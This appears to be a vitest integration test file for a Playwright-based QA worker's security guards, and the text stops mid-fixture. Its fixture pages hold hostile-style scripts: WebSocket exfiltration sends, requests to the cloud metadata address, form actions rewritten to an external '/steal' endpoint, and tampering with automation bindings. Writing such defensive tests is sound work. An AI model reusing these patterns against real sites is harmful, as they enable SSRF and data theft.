import crypto from 'node:crypto';
import { mkdtemp, rm } from 'node:fs/promises';
import {
  createServer,
  type IncomingMessage,
  type Server,
  type ServerResponse,
} from 'node:http';
import type { AddressInfo, Socket } from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright';
import { afterAll, beforeAll, beforeEach, describe, expect, it } from 'vitest';
import { parseWorkerConfig } from '../src/config/env.js';
import { PlaywrightJobRunner } from '../src/execution/playwright-runner.js';
import type { FormActionPlanEntry } from '../src/interactive/action-planner.js';
import {
  createInactiveMutatingGuard,
  evaluateFormRequestGuard,
  executeFormValidationAction,
  type MutatingRequestGuardState,
} from '../src/interactive/form-tester.js';
import { ensureArtifactsDirectories } from '../src/security/artifacts.js';
import {
  defaultDnsResolver,
  WorkerUrlSecurityService,
} from '../src/security/url-security.js';
import type { ExecutionJobRequest } from '../src/types/contracts.js';

const TEST_SECRET = 'test-worker-shared-secret-value-123456';

function writeWebSocketHandshake(req: IncomingMessage, socket: Socket): void {
  const key = req.headers['sec-websocket-key'];
  if (typeof key !== 'string') {
    socket.destroy();
    return;
  }
  const accept = crypto
    .createHash('sha1')
    .update(`${key}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`)
    .digest('base64');
  socket.write(
    [
      'HTTP/1.1 101 Switching Protocols',
      'Upgrade: websocket',
      'Connection: Upgrade',
      `Sec-WebSocket-Accept: ${accept}`,
      '',
      '',
    ].join('\r\n'),
  );
}

describe('Milestone 5B Security Hardening (Playwright Chromium integration)', () => {
  let fixtureServer: Server;
  let fixtureOrigin: string;
  let externalServer: Server;
  let externalOrigin: string;
  let tempArtifactsDir: string;

  const openSockets = new Set<Socket>();

  let externalHttpHits = 0;
  let externalWsUpgrades = 0;
  let fixtureWsUpgrades = 0;
  let wsOpenOkUpgrades = 0;
  let fixtureWsFrames = 0;
  let safePostHits = 0;
  let getSubmitHits = 0;
  let logoutHits = 0;
  let deleteHits = 0;
  let popupDestHits = 0;
  let safeWorkerScriptHits = 0;
  let workerSafeGetHits = 0;
  let guardedWorkerScriptHits = 0;
  let workerSideEffectHits = 0;
  let sharedWorkerScriptHits = 0;
  let sharedSideEffectHits = 0;
  let dynamicWorkerScriptHits = 0;
  let dynamicWorkerSideEffectHits = 0;
  let tamperWorkerHits = 0;
  let restorePostLeakHits = 0;
  let delayedRestoreVisitCount = 0;
  let cleanupAsyncLeakHits = 0;
  let failRestoreEndpoint = false;
  let audioWorkletModuleHits = 0;
  let paintWorkletModuleHits = 0;
  let audioWorkletSideEffectHits = 0;
  let paintWorkletSideEffectHits = 0;

  beforeAll(async () => {
    tempArtifactsDir = await mkdtemp(
      path.join(os.tmpdir(), 'autoqa-m5b-sec-pw-'),
    );

    externalServer = createServer((_req, res) => {
      externalHttpHits += 1;
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end('<html><head><title>External</title></head><body>External</body></html>');
    });
    externalServer.on('upgrade', (req, socket) => {
      const s = socket as Socket;
      openSockets.add(s);
      s.on('error', () => undefined);
      s.on('close', () => openSockets.delete(s));
      externalWsUpgrades += 1;
      writeWebSocketHandshake(req, s);
    });
    await new Promise<void>((resolve) => {
      externalServer.listen(0, '127.0.0.1', () => resolve());
    });
    const externalPort = (externalServer.address() as AddressInfo).port;
    externalOrigin = `http://127.0.0.1:${externalPort}`;

    fixtureServer = createServer((req: IncomingMessage, res: ServerResponse) => {
      const reqUrl = new URL(req.url ?? '/', 'http://127.0.0.1');
      const pathname = reqUrl.pathname;

      if (pathname === '/api/safe-prefs') {
        safePostHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
        return;
      }

      if (pathname === '/api/get-submit') {
        getSubmitHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<html><head><title>Submitted</title></head><body>GET Submitted</body></html>');
        return;
      }

      if (pathname === '/logout') {
        logoutHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('logged out');
        return;
      }

      if (pathname === '/item' || pathname === '/delete-account') {
        deleteHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/plain' });
        res.end('deleted');
        return;
      }

      if (pathname === '/api/popup-dest') {
        popupDestHits += 1;
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end('<html><head><title>Popup</title></head><body>Popup Dest</body></html>');
        return;
      }

      if (pathname === '/api/worker-safe-get') {
        workerSafeGetHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
        return;
      }

      if (pathname === '/api/worker-side-effect') {
        workerSideEffectHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
        return;
      }

      if (pathname === '/api/shared-side-effect') {
        sharedSideEffectHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ ok: true }));
        return;
      }

      if (pathname === '/api/cleanup-async-leak') {
        cleanupAsyncLeakHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ leaked: true }));
        return;
      }

      if (pathname === '/api/after-cleanup') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ postCleanupOk: true }));
        return;
      }

      if (pathname === '/safe-worker.js') {
        safeWorkerScriptHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`
          fetch('/api/worker-safe-get', { method: 'POST' }).catch(() => {});
        `);
        return;
      }

      if (pathname === '/guarded-worker.js') {
        guardedWorkerScriptHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`
          fetch('/api/worker-side-effect', { method: 'POST' }).catch(() => {});
          try { new WebSocket('ws://' + location.host + '/ws-from-worker'); } catch {}
        `);
        return;
      }

      if (pathname === '/shared-worker.js') {
        sharedWorkerScriptHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`
          onconnect = (e) => {
            fetch('/api/shared-side-effect', { method: 'POST' }).catch(() => {});
            e.ports[0].postMessage('shared-ran');
          };
        `);
        return;
      }

      if (
        pathname === '/iframe-worker-sink' ||
        pathname === '/srcdoc-worker-sink' ||
        pathname === '/nested-worker-sink' ||
        pathname === '/variant-url-sink' ||
        pathname === '/subclass-sink' ||
        pathname === '/reflect-sink' ||
        pathname === '/non-new-sink'
      ) {
        dynamicWorkerScriptHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`fetch('/api/dynamic-worker-side-effect', { method: 'POST' }).catch(() => {});`);
        return;
      }

      if (
        pathname === '/api/dynamic-worker-side-effect' ||
        pathname === '/blob-worker-sink' ||
        pathname === '/data-worker-sink'
      ) {
        dynamicWorkerSideEffectHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ leaked: true }));
        return;
      }

      if (pathname === '/nested-worker-frame') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html><body>
            <script>
              try {
                new Worker('/nested-worker-sink');
              } catch (e) {
                window.parent.__nestedIframeBlocked = e.name;
              }
            </script>
          </body></html>`);
        return;
      }

      if (pathname === '/tamper-worker-sink') {
        tamperWorkerHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end('postMessage("tamper-ran");');
        return;
      }

      if (pathname === '/api/restore-post-leak') {
        restorePostLeakHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ leaked: true }));
        return;
      }

      if (pathname === '/redir-to-external-port') {
        res.writeHead(302, { Location: `${externalOrigin}/redirect-sink` });
        res.end();
        return;
      }

      if (pathname === '/redir-to-public-external') {
        res.writeHead(302, {
          Location: 'https://external-public.example.org/collect',
        });
        res.end();
        return;
      }

      if (pathname === '/redir-to-destructive-get') {
        res.writeHead(302, { Location: '/logout' });
        res.end();
        return;
      }

      // 1. WebSocket attempts during guarded form interaction
      if (pathname === '/ws-during-form') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>WS Form Fixture</title></head>
            <body>
              <main>
                <h1>WebSocket Guard</h1>
                <form id="ws-req-form" method="post" action="/api/safe-prefs">
                  <label for="ws-name">Name</label>
                  <input id="ws-name" name="name" type="text" required />
                  <button id="ws-req-btn" type="submit">Save</button>
                </form>
                <form id="ws-email-form" method="get" action="/api/get-submit">
                  <label for="ws-email">Email</label>
                  <input id="ws-email" name="email" type="email" required />
                  <button id="ws-email-btn" type="submit">Preview</button>
                </form>
                <script>
                  document.getElementById('ws-req-btn').addEventListener('click', function () {
                    try { new WebSocket('ws://' + location.host + '/ws-sink'); } catch {}
                  });
                  document.getElementById('ws-email').addEventListener('blur', function () {
                    try { new WebSocket('${externalOrigin.replace('http://', 'ws://')}/ws-ext'); } catch {}
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 1b. Pre-existing WebSocket opened outside form guard sends message during guarded interaction + SSRF WS on load
      if (pathname === '/ws-preexisting-send') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Preexisting WS Fixture</title></head>
            <body>
             <main id="ws-fixture-main" hidden>
                <h1>Preexisting WS</h1>
                <form id="ws-send-form" method="post" action="/api/safe-prefs">
                  <label for="wss-name">Name</label>
                  <input id="wss-name" name="name" type="text" required />
                  <button id="wss-btn" type="submit">Save</button>
                </form>
                
                // <script>
                //   var liveWs = new WebSocket('ws://' + location.host + '/ws-open-ok');
                //   try { new WebSocket('${externalOrigin.replace('http://', 'ws://')}/ws-ssrf'); } catch {}
                //   try { new WebSocket('ws://169.254.169.254/latest'); } catch {}
                //   document.getElementById('wss-btn').addEventListener('click', function () {
                //     if (liveWs.readyState !== 1) {
                //       throw new Error('Expected liveWs.readyState === 1 before sending, got ' + liveWs.readyState);
                //     }
                //     liveWs.send('exfiltrate-form-click');
                //   });
                // </script>
                <script>
  var liveWs = new WebSocket('ws://' + location.host + '/ws-open-ok');

  var fixtureMain = document.getElementById('ws-fixture-main');

  // Reveal the page only after the WebSocket handshake succeeds.
  liveWs.addEventListener('open', function () {
    fixtureMain.hidden = false;
  }, { once: true });

  try { new WebSocket('${externalOrigin.replace('http://', 'ws://')}/ws-ssrf'); } catch {}
  try { new WebSocket('ws://169.254.169.254/latest'); } catch {}

  document.getElementById('wss-btn').addEventListener('click', function () {
    if (liveWs.readyState !== WebSocket.OPEN) {
      throw new Error(
        'Expected live WebSocket to be OPEN before sending, got ' + liveWs.readyState
      );
    }

    liveWs.send('exfiltrate-form-click');
  });
</script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 1c. WebSocket credential & sensitive query parameter redaction fixture
      if (pathname === '/ws-secret-redaction') {
        const emitConsole = reqUrl.searchParams.get('emitConsole') === '1';
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>WS Redaction Fixture</title></head>
            <body>
              <main>
                <h1>WS Redaction</h1>
                <script>
                  try {
                    new WebSocket(
                      'ws://alice:TopSecretPass99@${externalOrigin.replace('http://', '')}/ws?token=TokSecret11&sessionId=SessSecret22&auth_key=AuthKey33&accessKey=AccKey44&private_key=PrivKey55&bearer=BearerSecret66&room=qa'
                    );
                  } catch {}
                  ${
                    emitConsole
                      ? `console.error('Leak test https://bob:ConsolePass88@${externalOrigin.replace('http://', '')}/cb?bearer=ConsoleBearer99&private_key=ConsolePriv00&room=qa');`
                      : ''
                  }
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 2. Dedicated Worker & SharedWorker fail-closed protection fixture
      if (pathname === '/worker-and-sharedworker') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Worker Guard Fixture</title></head>
            <body>
              <main>
                <h1>Worker Guard</h1>
                <form id="worker-spawn-form" method="post" action="/api/safe-prefs">
                  <label for="wf-name">Name</label>
                  <input id="wf-name" name="name" type="text" required />
                  <button id="wf-btn" type="submit">Save</button>
                </form>
                <script>
                  // Under fail-closed policy, Dedicated Workers MUST be blocked synchronously even on load.
                  try {
                    new Worker('/safe-worker.js');
                  } catch (e) {
                    window.__topWorkerBlocked = e.name;
                  }

                  // SharedWorker must also be blocked synchronously.
                  try {
                    new SharedWorker('/shared-worker.js');
                  } catch (e) {
                    window.__sharedWorkerBlocked = e.name;
                  }

                  document.getElementById('wf-btn').addEventListener('click', function () {
                    try {
                      new Worker('/guarded-worker.js');
                    } catch (e) {
                      window.__guardedWorkerError = e.name;
                    }
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 2b. Dynamic iframe, srcdoc, nested iframe, and Worker constructor variants fixture
      if (pathname === '/dynamic-iframe-and-variants') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Dynamic Iframe Worker Fixture</title></head>
            <body>
              <main>
                <h1>Dynamic Iframe & Variants</h1>
                <form id="dyn-worker-form" method="post" action="/api/safe-prefs">
                  <label for="dw-name">Name</label>
                  <input id="dw-name" name="name" type="text" required />
                  <button id="dw-btn" type="submit">Save</button>
                </form>
                <script>
                  document.getElementById('dw-btn').addEventListener('click', function () {
                    // 1. Dynamic about:blank iframe synchronous Worker attempt
                    try {
                      var f1 = document.createElement('iframe');
                      document.body.appendChild(f1);
                      new f1.contentWindow.Worker('/iframe-worker-sink');
                    } catch {}

                    // 2. Dynamic srcdoc iframe synchronous Worker attempt
                    try {
                      var f2 = document.createElement('iframe');
                      f2.srcdoc = '<script>try{new Worker("/srcdoc-worker-sink")}catch{}<\\/script>';
                      document.body.appendChild(f2);
                    } catch {}

                    // 3. Server-served nested iframe synchronous Worker attempt
                    try {
                      var f3 = document.createElement('iframe');
                      f3.src = '/nested-worker-frame';
                      document.body.appendChild(f3);
                    } catch {}

                    // 4. Worker(URL, options), subclassing, Reflect.construct, non-new, blob:, data:
                    try { new Worker(new URL('/variant-url-sink', location.href), { type: 'module', name: 'mod' }); } catch {}
                    try {
                      class CustomWorker extends Worker {}
                      new CustomWorker('/subclass-sink');
                    } catch {}
                    try { Reflect.construct(Worker, ['/reflect-sink']); } catch {}
                    try { Worker('/non-new-sink'); } catch {}
                    try {
                      var blob = new Blob(['fetch("/blob-worker-sink", { method: "POST" });'], { type: 'application/javascript' });
                      new Worker(URL.createObjectURL(blob));
                    } catch {}
                    try {
                      new Worker('data:application/javascript,fetch("' + location.origin + '/data-worker-sink",{method:"POST"})');
                    } catch {}
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 3b. Binding forgery, global tampering, and console suppression fixture
      if (pathname === '/tamper-and-forge') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Tamper & Forge Fixture</title></head>
            <body>
              <main>
                <h1>Tamper & Forge</h1>
                <form id="safe-tamper-form" method="post" action="/api/safe-prefs">
                  <label for="st-name">Safe Name</label>
                  <input id="st-name" name="safeName" type="text" required />
                  <button id="st-btn" type="submit">Save Safe</button>
                </form>
                <form id="tamper-bypass-form" method="post" action="/api/safe-prefs">
                  <label for="tb-name">Bypass Name</label>
                  <input id="tb-name" name="bypassName" type="text" required />
                  <button id="tb-btn" type="submit">Save Bypass</button>
                </form>
                <script>
                  // Attempt to discover & invoke any exposed AutoQA/Playwright bindings
                  var discoveredBindings = Object.getOwnPropertyNames(window).filter(function (k) {
                    return k.indexOf('autoqa') !== -1 || k.indexOf('playwright') !== -1;
                  });
                  window.__discoveredBindingsCount = discoveredBindings.length;
                  for (var i = 0; i < discoveredBindings.length; i++) {
                    try { window[discoveredBindings[i]]({ kind: 'worker', url: 'https://forged.example/w.js' }); } catch {}
                  }
                  try { window.__playwright__binding__controller__.callBinding('fake', { kind: 'worker' }); } catch {}

                  // Attempt to suppress console output and poison built-ins
                  console.debug = function () {};
                  console.error = function () {};
                  console.warn = function () {};
                  console.log = function () {};
                  Object.prototype.toJSON = function () { return 'poisoned'; };
                  window.URL = function () { throw new Error('poisoned URL'); };
                  window.JSON = { stringify: function () { return 'poisoned'; }, parse: JSON.parse };

                  // Attempt to overwrite/delete/redefine Worker & SharedWorker
                  try { window.Worker = function () { return {}; }; } catch {}
                  try { delete window.Worker; } catch {}
                  try { Object.defineProperty(window, 'Worker', { value: function () {} }); } catch {}
                  try { window.SharedWorker = function () { return {}; }; } catch {}

                  // Form 2 clicks Worker AFTER tampering & console suppression
                  document.getElementById('tb-btn').addEventListener('click', function () {
                    try { new Worker('/tamper-worker-sink'); } catch {}
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 4b. Delayed restoration load + page-initiated same-URL navigation impersonation
      if (pathname === '/delayed-restore-entry') {
        delayedRestoreVisitCount += 1;
        const visitNum = delayedRestoreVisitCount;
        const respond = () => {
          res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
          res.end(`<!doctype html>
            <html>
              <head><title>Delayed Restore Fixture</title></head>
              <body>
                <main>
                  <h1>Delayed Restore</h1>
                  <form id="delayed-restore-form" method="post" action="/api/safe-prefs">
                    <label for="dr-name">Name</label>
                    <input id="dr-name" name="name" type="text" value="OrigName" required />
                    <button id="dr-btn" type="submit">Save</button>
                  </form>
                  <script>
                    var drName = document.getElementById('dr-name');
                    drName.value = 'LiveDrName';
                    drName.addEventListener('change', function () {
                      history.pushState({}, '', '/mutated-before-delayed-restore');
                    });
                    document.getElementById('dr-btn').addEventListener('click', function () {
                      // Trigger a page-initiated same-URL navigation attempt toward the entry URL during cleanup!
                      setTimeout(function () {
                        location.href = '/delayed-restore-entry';
                      }, 30);
                    });
                    if (${visitNum} >= 2) {
                      // Simulate activity firing DURING restoration document load before 'load' completes
                      fetch('/api/restore-post-leak', { method: 'POST', body: '{}' }).catch(function () {});
                    }
                  </script>
                  ${visitNum >= 2 ? '<img src="/delayed-restore-asset.png" alt="delayed" />' : ''}
                </main>
              </body>
            </html>`);
        };
        if (visitNum >= 2) {
          setTimeout(respond, 120);
        } else {
          respond();
        }
        return;
      }

      if (pathname === '/delayed-restore-asset.png') {
        setTimeout(() => {
          res.writeHead(200, { 'Content-Type': 'image/png' });
          res.end(
            Buffer.from(
              'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=',
              'base64',
            ),
          );
        }, 120);
        return;
      }

      // 4c. Fragment entry URL restoration + full runner cleanup fixture
      if (pathname === '/fragment-entry') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Fragment Entry Fixture</title></head>
            <body>
              <main>
                <h1>Fragment Entry</h1>
                <form id="frag-form" method="post" action="/api/safe-prefs">
                  <label for="fg-name">Name</label>
                  <input id="fg-name" name="name" type="text" value="FragOrig" required />
                  <button id="fg-btn" type="submit">Save</button>
                </form>
                <div id="fg-blocker" style="position:fixed; inset:0; z-index:9999; background:rgba(0,0,0,0.01);"></div>
                <script>
                  document.getElementById('fg-name').value = 'FragLive';
                  document.getElementById('fg-name').addEventListener('change', function () {
                    history.pushState({}, '', '/mutated-from-fragment');
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 3. Popup and _blank form handling
      if (pathname === '/popup-and-blank-forms') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Popup Form Fixture</title></head>
            <body>
              <main>
                <h1>Popup Forms</h1>
                <form id="static-blank-form" method="post" action="/api/popup-dest" target="_blank">
                  <label for="sb-name">Name</label>
                  <input id="sb-name" name="name" type="text" required />
                  <button id="sb-btn" type="submit">Open Blank</button>
                </form>

                <form id="static-formtarget-form" method="post" action="/api/safe-prefs">
                  <label for="sft-name">Name</label>
                  <input id="sft-name" name="name" type="text" required />
                  <button id="sft-btn" type="submit" formtarget="_blank">Submit Blank</button>
                </form>

                <form id="runtime-popup-form" method="post" action="/api/safe-prefs">
                  <label for="rp-name">Name</label>
                  <input id="rp-name" name="name" type="text" required />
                  <button id="rp-btn" type="submit">Save Runtime Popup</button>
                </form>

                <form id="runtime-about-blank-form" method="post" action="/api/safe-prefs">
                  <label for="rab-name">Item</label>
                  <input id="rab-name" name="item" type="text" required />
                  <button id="rab-btn" type="submit">Save About Blank</button>
                </form>

                <script>
                  document.getElementById('rp-btn').addEventListener('click', function () {
                    var f = document.getElementById('runtime-popup-form');
                    f.setAttribute('target', '_blank');
                    f.setAttribute('action', '/api/popup-dest');
                    f.submit();
                  });
                  document.getElementById('rab-btn').addEventListener('click', function () {
                    window.open('about:blank', '_blank');
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 4. Redirect & destructive GET security fixture
      if (pathname === '/redirect-security-forms') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Redirect Security Fixture</title></head>
            <body>
              <main>
                <h1>Redirect Security</h1>
                <form id="form-redir-ext-port" method="post" action="/api/safe-prefs">
                  <label for="f1">F1</label>
                  <input id="f1" name="f1" type="text" required />
                  <button id="b1" type="submit">Submit 1</button>
                </form>
                <form id="form-redir-public-ext" method="post" action="/api/safe-prefs">
                  <label for="f2">F2</label>
                  <input id="f2" name="f2" type="text" required />
                  <button id="b2" type="submit">Submit 2</button>
                </form>
                <form id="form-redir-logout" method="post" action="/api/safe-prefs">
                  <label for="f3">F3</label>
                  <input id="f3" name="f3" type="text" required />
                  <button id="b3" type="submit">Submit 3</button>
                </form>
                <form id="form-js-get-submit" method="post" action="/api/safe-prefs">
                  <label for="f4">F4</label>
                  <input id="f4" name="f4" type="text" required />
                  <button id="b4" type="submit">Submit 4</button>
                </form>
                <form id="form-passive-destructive" method="post" action="/api/safe-prefs">
                  <label for="f5">F5</label>
                  <input id="f5" name="f5" type="text" required />
                  <button id="b5" type="submit">Submit 5</button>
                </form>
                <script>
                  document.getElementById('b1').addEventListener('click', function () {
                    var img = document.createElement('img');
                    img.src = '/redir-to-external-port';
                    document.body.appendChild(img);
                  });
                  document.getElementById('b2').addEventListener('click', function () {
                    var img = document.createElement('img');
                    img.src = '/redir-to-public-external';
                    document.body.appendChild(img);
                  });
                  document.getElementById('b3').addEventListener('click', function () {
                    var img = document.createElement('img');
                    img.src = '/redir-to-destructive-get';
                    document.body.appendChild(img);
                  });
                  document.getElementById('b4').addEventListener('click', function () {
                    var hiddenGet = document.createElement('form');
                    hiddenGet.method = 'GET';
                    hiddenGet.action = '/api/get-submit';
                    document.body.appendChild(hiddenGet);
                    hiddenGet.submit();
                  });
                  document.getElementById('b5').addEventListener('click', function () {
                    var img1 = document.createElement('img');
                    img1.src = '/logout';
                    var img2 = document.createElement('img');
                    img2.src = '/item?action=delete';
                    document.body.appendChild(img1);
                    document.body.appendChild(img2);
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 5. Exception cleanup fixture (occluded click timeout, pushState + DOM detach, async cleanup request)
      if (pathname === '/exception-cleanup') {
        if (failRestoreEndpoint) {
          res.writeHead(500, { 'Content-Type': 'text/html; charset=utf-8' });
          res.end('<html><head><title>Error</title></head><body>500</body></html>');
          return;
        }
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Exception Cleanup Fixture</title></head>
            <body>
              <main style="position:relative;">
                <h1>Exception Cleanup</h1>
                <form id="cleanup-form" method="post" action="/api/safe-prefs">
                  <label for="cl-name">Name</label>
                  <input id="cl-name" name="displayName" type="text" value="DefaultHtml" required />

                  <label for="cl-bio">Bio</label>
                  <textarea id="cl-bio" name="bio" required></textarea>

                  <input id="cl-hidden" name="csrfToken" type="hidden" value="UltraSecretHidden!42" />
                  <label for="cl-otp">One-Time Code</label>
                  <input id="cl-otp" name="otpToken" type="text" autocomplete="one-time-code" value="UltraSecretOtp!42" />

                  <label for="cl-terms">Terms</label>
                  <input id="cl-terms" name="terms" type="checkbox" required />

                  <label><input id="cl-r1" name="tier" type="radio" value="free" required /> Free</label>
                  <label><input id="cl-r2" name="tier" type="radio" value="pro" required /> Pro</label>

                  <label for="cl-plan">Plan</label>
                  <select id="cl-plan" name="plan" required>
                    <option value="">Select</option>
                    <option value="monthly">Monthly</option>
                    <option value="annual">Annual</option>
                  </select>

                  <button id="cl-submit" type="submit">Save Cleanup Form</button>
                </form>
                <div id="click-blocker" style="display:none; position:fixed; inset:0; z-index:9999; background:rgba(0,0,0,0.01);"></div>
                <script>
                  document.getElementById('cl-name').value = 'LiveCustomName';
                  document.getElementById('cl-bio').value = 'LiveCustomBio';
                  document.getElementById('cl-terms').checked = true;
                  document.getElementById('cl-r2').checked = true;
                  document.getElementById('cl-plan').selectedIndex = 2;

                  window.__enableAsyncCleanupLeak = false;
                  document.getElementById('cl-name').addEventListener('change', function () {
                    if (window.__enableAsyncCleanupLeak && this.value === 'LiveCustomName') {
                      setTimeout(function () {
                        fetch('/api/cleanup-async-leak', { method: 'POST', body: '{}' }).catch(function () {});
                      }, 15);
                    }
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // 7. Runtime formaction/formmethod/formtarget mutation fixture
      if (pathname === '/runtime-mutation-forms') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Runtime Mutation Fixture</title></head>
            <body>
              <main>
                <h1>Runtime Mutation</h1>
                <form id="mut-action-ext" method="post" action="/api/safe-prefs">
                  <label for="m1">M1</label>
                  <input id="m1" name="m1" type="text" value="OrigM1" required />
                  <button id="mb1" type="submit">Save 1</button>
                </form>
                <form id="mut-action-destructive" method="post" action="/api/safe-prefs">
                  <label for="m2">M2</label>
                  <input id="m2" name="m2" type="text" value="OrigM2" required />
                  <button id="mb2" type="submit">Save 2</button>
                </form>
                <form id="mut-method-get" method="post" action="/api/safe-prefs">
                  <label for="m3">M3</label>
                  <input id="m3" name="m3" type="text" value="OrigM3" required />
                  <button id="mb3" type="submit">Save 3</button>
                </form>
                <form id="mut-target-blank" method="post" action="/api/safe-prefs">
                  <label for="m4">M4</label>
                  <input id="m4" name="m4" type="text" value="OrigM4" required />
                  <button id="mb4" type="submit">Save 4</button>
                </form>
                <script>
                  // Mutate submit button attributes during input/change preparation BEFORE click runs!
                  document.getElementById('m1').addEventListener('change', function () {
                    document.getElementById('mb1').setAttribute('formaction', '${externalOrigin}/steal');
                  });
                  document.getElementById('m2').addEventListener('change', function () {
                    document.getElementById('mb2').setAttribute('formaction', '/delete-account');
                  });
                  document.getElementById('m3').addEventListener('change', function () {
                    document.getElementById('mb3').setAttribute('formmethod', 'get');
                  });
                  document.getElementById('m4').addEventListener('change', function () {
                    document.getElementById('mb4').setAttribute('formtarget', '_blank');
                  });
                </script>
              </main>
            </body>
          </html>`);
        return;
      }

      // AudioWorklet module script endpoint
      if (pathname === '/audio-processor.js') {
        audioWorkletModuleHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`
          class TestProcessor extends AudioWorkletProcessor {
            process() {
              // Attempt side-effect during processing
              fetch('/api/audio-worklet-side-effect', { method: 'POST' }).catch(() => {});
              return true;
            }
          }
          registerProcessor('test-processor', TestProcessor);
        `);
        return;
      }

      // PaintWorklet module script endpoint
      if (pathname === '/paint-processor.js') {
        paintWorkletModuleHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end(`
          class TestPainter {
            paint(ctx, size) {
              // Attempt side-effect during painting
              fetch('/api/paint-worklet-side-effect', { method: 'POST' }).catch(() => {});
              ctx.fillStyle = 'blue';
              ctx.fillRect(0, 0, size.width, size.height);
            }
          }
          registerPaint('test-painter', TestPainter);
        `);
        return;
      }

      // AudioWorklet side-effect endpoint
      if (pathname === '/api/audio-worklet-side-effect') {
        audioWorkletSideEffectHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ leaked: true }));
        return;
      }

      // PaintWorklet side-effect endpoint
      if (pathname === '/api/paint-worklet-side-effect') {
        paintWorkletSideEffectHits += 1;
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ leaked: true }));
        return;
      }

      // 8. AudioWorklet and CSS.paintWorklet fixture
      if (pathname === '/audioworklet-and-paintworklet') {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        res.end(`<!doctype html>
          <html>
            <head><title>Worklet Fixture</title></head>
            <body>
              <main>
                <h1>AudioWorklet & PaintWorklet</h1>
                <form id="worklet-form" method="post" action="/api/safe-prefs">
                  <label for="wl-name">Name</label>
                  <input id="wl-name" name="name" type="text" required />
                  <button id="wl-btn" type="submit">Save</button>
                </form>
                <div style="width:100px;height:100px;background:paint(test-painter);"></div>
                <script>
                  // Attempt AudioWorklet load on page load
                  (async function() {
                    try {
                      const audioCtx = new AudioContext();
                      await audioCtx.audioWorklet.addModule('/audio-processor.js');
                      window.__audioWorkletLoaded = true;
                    } catch (e) {
                      window.__audioWorkletBlocked = e.name;
                      window.__audioWorkletMessage = e.message;
                    }
                  })();

                  // Attempt CSS.paintWorklet load on page load
                  (async function() {
                    try {
                      await CSS.paintWorklet.addModule('/paint-processor.js');
                      window.__paintWorkletLoaded = true;
                    } catch (e) {
                      window.__paintWorkletBlocked = e.name;
                      window.__paintWorkletMessage = e.message;
                    }
                  })();

                  // Attempt AudioWorklet during form interaction
                  document.getElementById('wl-btn').addEventListener('click', async function () {
                    try {
                      const audioCtx2 = new AudioContext();
